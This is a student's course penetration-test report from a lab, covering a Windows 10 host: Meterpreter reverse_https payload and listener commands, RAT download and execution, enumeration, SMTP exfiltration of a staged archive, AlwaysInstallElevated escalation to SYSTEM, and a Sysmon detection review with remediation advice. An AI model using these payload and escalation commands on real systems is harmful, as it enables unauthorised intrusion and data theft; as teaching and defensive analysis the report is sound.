Lab initially written in my own formatting as I didn't see the bit at the bottom.  This is the result of telling Claude to format my original work into the provided template.

# Penetration Test Report: First Campaign

**Course:** SEC-335
**Date:** October 7, 2026
**Tester:** Trevor Nugent
**Target Host:** DESKTOP-64LA2VE — Windows 10 Workstation (user `champuser`)
**C2 / Attacker Host:** Kali Linux (`10.0.17.23`)
**Objective:** Simulate a Red Team operation covering initial access, host enumeration, non-standard data exfiltration, and local privilege escalation, and assess detection coverage.

---

## 1. Executive Summary

This assessment established a foothold on a Windows 10 workstation as a standard user (`champuser`) using valid credentials, performed host reconnaissance with native Meterpreter modules and a custom enumeration script, exfiltrated the staged data over a non-standard channel (SMTP) to evade web-traffic monitoring, and escalated from standard user to `NT AUTHORITY\SYSTEM` by abusing the `AlwaysInstallElevated` misconfiguration. The Sysmon review confirmed the full activity chain in the process-creation logs. The findings point to a need for stricter application/installer control (removing `AlwaysInstallElevated`), encryption and monitoring of staged data, and tighter egress filtering.

---

## 2. Methodology

### Phase 0: RAT Development

**Objective:** Create two RATs using `msfvenom`'s `reverse_https` Meterpreter module (no port below 12000) and configure one listener.

**Payload generation — RAT #1:**
```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.23 LPORT=14384 -f exe -o ratPayload.exe
```

`[MISSING — RAT #2]` The assignment requires **two** RATs; only `ratPayload.exe` is documented and present in the Sysmon logs. Add the second payload's generation command (and any required screenshot).

**Listener setup (one handler, for the Phase 1 attack):**
```bash
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_https
set lhost 10.0.17.23
set lport 14384
exploit
```

**Parameter justifications:**

| Parameter | Value | Justification |
| :--- | :--- | :--- |
| `payload` | `windows/meterpreter/reverse_https` | HTTPS-based reverse connection; C2 traffic is wrapped in TLS so it blends with normal encrypted web traffic and resists inspection, making it stealthier than a plain `reverse_tcp` payload. |
| `LHOST` | `10.0.17.23` | The attacker/C2 (Kali) IP the implant calls back to. Must match the handler's `LHOST` so the beacon reaches the listener. |
| `LPORT` | `14384` | High, non-standard port (>12000 per assignment constraint). High ports attract less default scrutiny than well-known ports. The payload's `LPORT` must match the handler's `LPORT`. |
| `-f exe` | `exe` | Produces a standalone Windows executable suitable for CLI download-and-run on the target. |
| `-o ratPayload.exe` | filename | Output file written for staging on the C2 / delivery to the target. |

`reverse_https` must use the same `LHOST`/`LPORT` on both the payload and the handler, or the callback will not be received.

---

### Phase 1: Initial Access and Payload Deployment

**Chosen vector — Option B: Darknet Credential Simulation.**

Valid `champuser` credentials were obtained from a simulated compromised darknet database. The attacker authenticated to the Windows 10 host over RDP (graphical login) using those stolen credentials, then used the command line to download the RAT binary from the C2 server with `scp` over SSH and execute it, establishing a Meterpreter session as the standard user.

**Session output — field definitions.** The `sessions` output displays the following fields for each session:

* **Id** — Sequential identifier assigned at session creation.
* **Name** — Optional label for the session, if one has been set.
* **Type** — The Meterpreter payload type for the session.
* **Information** — The username and device (host) connected.
* **Connection** — The source and target IP and port for the session.

**CLI commands used to verify the foothold as `champuser`:**
```text
sysinfo
getuid
whoami
```

Foothold confirmed as the standard user `champuser` via `getuid`:
<img width="363" height="58" alt="getuid — champuser foothold" src="https://github.com/user-attachments/assets/ec208350-7f21-4358-b65e-685be6af188f" />

`[MISSING — SCREENSHOT]` Kali showing the **opened session** (`sessions` output) — no matching image was in your document; this is a distinct Phase 1 requirement from the `getuid` proof above.

---

### Phase 2: Host Enumeration and Data Staging

**Meterpreter modules executed (5):**

| # | Module / Command | Command Executed | Key Information Retrieved |
| :-- | :--- | :--- | :--- |
| 1 | `getuid` | `getuid` | System name and current username (confirms execution context). |
| 2 | `sysinfo` | `sysinfo` | Device name, operating system/build, and architecture (x64). |
| 3 | `ps` | `ps` | List of all running processes (PIDs, names, owning users). |
| 4 | `getprivs` | `getprivs` | Interesting privileges held by the current user token. |
| 5 | `route` | `route` | Active network routes / connections on the host. |

**1. getuid** — Displays the system name and current username.
<img width="363" height="58" alt="getuid" src="https://github.com/user-attachments/assets/ec208350-7f21-4358-b65e-685be6af188f" />

**2. sysinfo** — Displays the device name, operating system, and architecture.
<img width="450" height="149" alt="sysinfo" src="https://github.com/user-attachments/assets/cdeac652-affd-4d7e-a98f-11349871610a" />

**3. ps** — Lists all currently running processes.
<img width="261" height="482" alt="ps" src="https://github.com/user-attachments/assets/31a58a4f-bcd2-48b2-9e6e-2c5ebe4ca895" />

**4. getprivs** — Shows the current user's privileges.
<img width="270" height="245" alt="getprivs" src="https://github.com/user-attachments/assets/01c981fc-117f-4c5f-8e8c-2e328d4cac26" />

**5. route** — Displays active network connections.
<img width="657" height="473" alt="route" src="https://github.com/user-attachments/assets/c1377623-345b-4a84-afa2-b9051c1fd59b" />

**Custom enumeration script.** The custom script (`enumerate.ps1`) gathers a range of system data on the compromised host — `whoami /all`, `net user`, `net localgroup Administrators`, `net session`, and related checks — writing each command's output to a separate file. These output files are then compressed into a single archive prior to exfiltration.

**Compression / staging.** The data was compressed into a `.zip` archive using the built-in `tar` utility (`tar -a -c -f enumerations_zip.zip "C:\temp\enumerations"`) and staged for exfiltration.

<img width="631" height="687" alt="staged compressed archive" src="https://github.com/user-attachments/assets/7ff80da4-ed41-4d29-8b20-632398dd70e0" />

---

### Phase 3: Non-Standard Data Exfiltration

**Method:** SMTP (email).

**Technical justification.** Email over SMTP is ubiquitous on corporate networks, so outbound mail traffic is expected and rarely blocked wholesale. Because the exfiltration rides a legitimately permitted protocol rather than HTTP/HTTPS web traffic, it avoids the web proxies, TLS-inspection appliances, and URL-filtering controls that typically watch browser-style traffic. A small archive attached to an outbound message is difficult to distinguish from ordinary business correspondence.

**How an organization could detect it:**

* **Destination/recipient tracking** — flag or block mail sent to external (non-corporate) domains, especially from hosts/accounts that don't normally send outbound mail.
* **Deep packet / content inspection** — a DLP system inspecting mail bodies and attachments for sensitive patterns, file types, or classification markings. This matters most when the mail server is reachable from outside the network.
* **Attachment/archive policy** — detect and quarantine unexpected archive attachments (e.g., `.zip`) and anomalous attachment sizes or volumes.
* **Egress restriction** — force all mail through a monitored relay and block direct SMTP egress (ports 25/465/587) from workstations.

**Verification on C2 (decompress):**
```bash
unzip enumerations_zip.zip -d enumerations
```

<img width="1683" height="1042" alt="exfil over SMTP" src="https://github.com/user-attachments/assets/569edd7a-3c91-415f-8052-1f6127c6addd" />

`[MISSING — SCREENSHOT]` On the C2: the extracted file listing (`ls enumerations/`) **and** the contents of one sample file (`cat enumerations/<file>`) to prove integrity/readability.

---

### Phase 4: Local Privilege Escalation (LPE)

**Vulnerability:** `AlwaysInstallElevated` misconfiguration.

**CVE identifier.** None. `AlwaysInstallElevated` is a **policy misconfiguration**, not a software defect, so it carries no CVE. It maps to **MITRE ATT&CK T1548 – Abuse Elevation Control Mechanism** (Windows Installer elevated-privileges policy abuse).

**Root cause.** Two registry values enable the behavior — one in the machine hive and one in the user hive:
```text
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
```
When **both** are set to `1`, the Windows Installer service runs `.msi` packages in the `NT AUTHORITY\SYSTEM` context regardless of which user launched them. The intent was to let standard users install approved software; the side effect is that any user-supplied `.msi` executes with full SYSTEM privileges.

**Exploit mechanism / how it bypasses controls.** An attacker crafts a malicious `.msi` whose payload is a SYSTEM-context callback. When a standard user launches it, the elevation is granted by the Installer service itself — no memory-safety bug or privilege-check exploit is needed; the OS behaves exactly as the misconfigured policy dictates. This sidesteps the normal standard-user boundary because the privileged action is performed by a trusted system service rather than by the attacker's own token.

**Link to Phase 2 enumeration.** The Phase 2 enumeration established that `champuser` held no administrative group membership (`net localgroup Administrators`), and `local_exploit_suggester` then reported `alwaysinstallelevated` as a viable candidate. With no admin path available, the misconfigured installer policy was the reliable route from standard user to SYSTEM.

```text
use post/multi/recon/local_exploit_suggester
```

<img width="813" height="295" alt="local_exploit_suggester alwaysinstallelevated" src="https://github.com/user-attachments/assets/44a59810-2144-4f42-9f6d-2c1ae7338157" />

**Verification on target.** The Sysmon logs confirm the escalation: `champuser` invoked `msiexec /quiet /qn /i setup.msi`, which was immediately followed by `msiexec.exe` executing as `NT AUTHORITY\SYSTEM` (the `-Embedding` installer service) — i.e., the user-launched `.msi` ran with SYSTEM privileges. (See Phase 5 table.)

`[MISSING — SCREENSHOT]` The Metasploit session after escalation showing `getuid` → `Server username: NT AUTHORITY\SYSTEM`.

---

### Phase 5: Log Analysis and Detection Evasion Review

**Log collection.** The `Microsoft-Windows-Sysmon/Operational` log was exported from the target and parsed for Event ID **1** (Process Create). The export contained 14,112 records (8,709 of them Event ID 1); the entries below are those tied to the Phase 1–4 activity on the graded run (2026-10-06).

**Execution table (Event ID 1):**

| Timestamp (UTC) | Process | Parent Process | Command Line (abridged) | Phase |
| :--- | :--- | :--- | :--- | :--- |
| 2026-10-06 22:30:58 | `scp.exe` | `powershell.exe` | `scp champuser@10.0.17.23:/var/lib/inetsim/smtp/zip/enumerations/ratPayload.exe ./ratPayload.exe` | 1 — RAT download |
| 2026-10-06 22:31:12 | `ratPayload.exe` | `powershell.exe` | `"C:\Users\champuser\Downloads\ratPayload.exe"` | 1 — RAT execution |
| 2026-09-21 21:48:06 | `powershell.exe` | `powershell.exe` | `powershell -ExecutionPolicy Bypass -File C:\temp\enumerate.ps1` | 2 — custom enum script |
| 2026-10-06 03:36:44 | `whoami.exe` | `cmd.exe` | `whoami` | 2 — enumeration |
| 2026-10-06 04:21:20 | `tar.exe` | `cmd.exe` | `tar -a -c -f enumerations_zip.zip "C:\temp\enumerations"` | 2 — staging |
| 2026-10-06 22:33:08 | `powershell.exe` | `ratPayload.exe` | `powershell -EncodedCommand <base64>` (gzip/base64 Meterpreter stager) | 1/2 — session activity |
| 2026-10-06 22:33:22 | `cmd.exe` | `ratPayload.exe` | `cmd.exe /c "echo. \| powershell get-host"` | 2 — session probe |
| 2026-10-06 22:57:49 | `msiexec.exe` | `cmd.exe` | `msiexec /quiet /qn /i setup.msi` (user `champuser`) | 4 — LPE trigger |
| 2026-10-06 22:59:11 | `msiexec.exe` | `msiexec.exe` | `MsiExec.exe -Embedding …` (user `NT AUTHORITY\SYSTEM`) | 4 — SYSTEM install |
| 2026-10-06 01:53:30 | `powershell.exe` | `cmd.exe` → `services.exe` | `powershell -nop -w hidden -noni -c <ScriptBlockLogging bypass + gzip stager>` (user `NT AUTHORITY\SYSTEM`) | 4 — SYSTEM payload |

> The custom enum script (`enumerate.ps1`) executed during an earlier prep session (2026-09-21); all other rows are from the 2026-10-06 graded run. The repeated `msiexec` attempts in the logs (`setup.smi`, `setup.exe`, `setup,msi`, `setupx.msi`) are mistyped variants before the successful `setup.msi` install.

**Detection analysis.**

*Likely detected:*
* **`msiexec /quiet /qn /i` from a user `cmd.exe`, immediately followed by a SYSTEM `msiexec -Embedding`** — this is the textbook `AlwaysInstallElevated` abuse pattern and is covered by standard Sigma rules. The burst of mistyped `msiexec` attempts made this especially noisy and easy to flag.
* **`ratPayload.exe` executing from `C:\Users\champuser\` and `\Downloads\` with a `powershell.exe` parent** — an unsigned binary launched from a user-profile path is a common high-confidence detection.
* **Encoded/hidden PowerShell** (`-EncodedCommand`, `-nop -w hidden -noni`, gzip+base64 blob) — classic Meterpreter PowerShell; the command line alone is a strong signature even though the payload attempted to disable ScriptBlockLogging.
* **`cmd.exe /c "echo. | powershell get-host"`** — Meterpreter's shell-channel probe, a known pattern.

*Potentially undetected:*
* **The `reverse_https` C2 beaconing itself** — TLS-encrypted, so process-creation logs never reveal it; network-side detection (JA3, beacon timing) would be required.
* **The SMTP exfil** — the archive was sent over the established session / mail service and produced no distinctive Event ID 1 process on the host, so process-creation monitoring alone would miss the actual data egress. Detection would depend on network/DLP controls.
* **The ScriptBlockLogging bypass** (`$fXXRs … EnableScriptBlockLogging = 0`) attempted to suppress PowerShell content logging, though Sysmon Event ID 1 still captured the process command line.

**Suggested improvement (TTP change).** The single most detectable moment was the storm of mistyped `msiexec` commands and the SYSTEM `-Embedding` follow-on. A cleaner operation would stage a correctly-named, signed-looking `.msi` outside the user profile and run it once, and would avoid the `cmd /c echo | powershell get-host` probes — collapsing a loud, repeated, highly-signatured burst into a single event. On the defensive side, removing `AlwaysInstallElevated` via GPO closes the vector outright.

---

## 3. Recommendations

1. **Remove `AlwaysInstallElevated`** — set both the HKLM and HKCU registry policy values to `0` (or unconfigure via GPO). This closes the Phase 4 escalation path entirely.
2. **Application / installer control** — restrict which users can run `.msi` packages and from where; apply WDAC/AppLocker to block untrusted installers and prevent shells from spawning unexpected children.
3. **Encrypt and monitor staged data** — the Phase 2 staging archive was unencrypted; require encryption for temporary/staged files and monitor user directories for archive creation.
4. **Egress filtering & DLP** — force outbound mail through a monitored relay, block direct SMTP egress from workstations, and apply DLP content inspection to catch archive/sensitive-data exfil.
5. **Detection tuning** — ensure Sysmon + PowerShell Script Block Logging are enabled and protected, and that Sigma rules cover `msiexec` AlwaysInstallElevated abuse, encoded/hidden PowerShell, and unsigned binaries executing from user-profile paths.
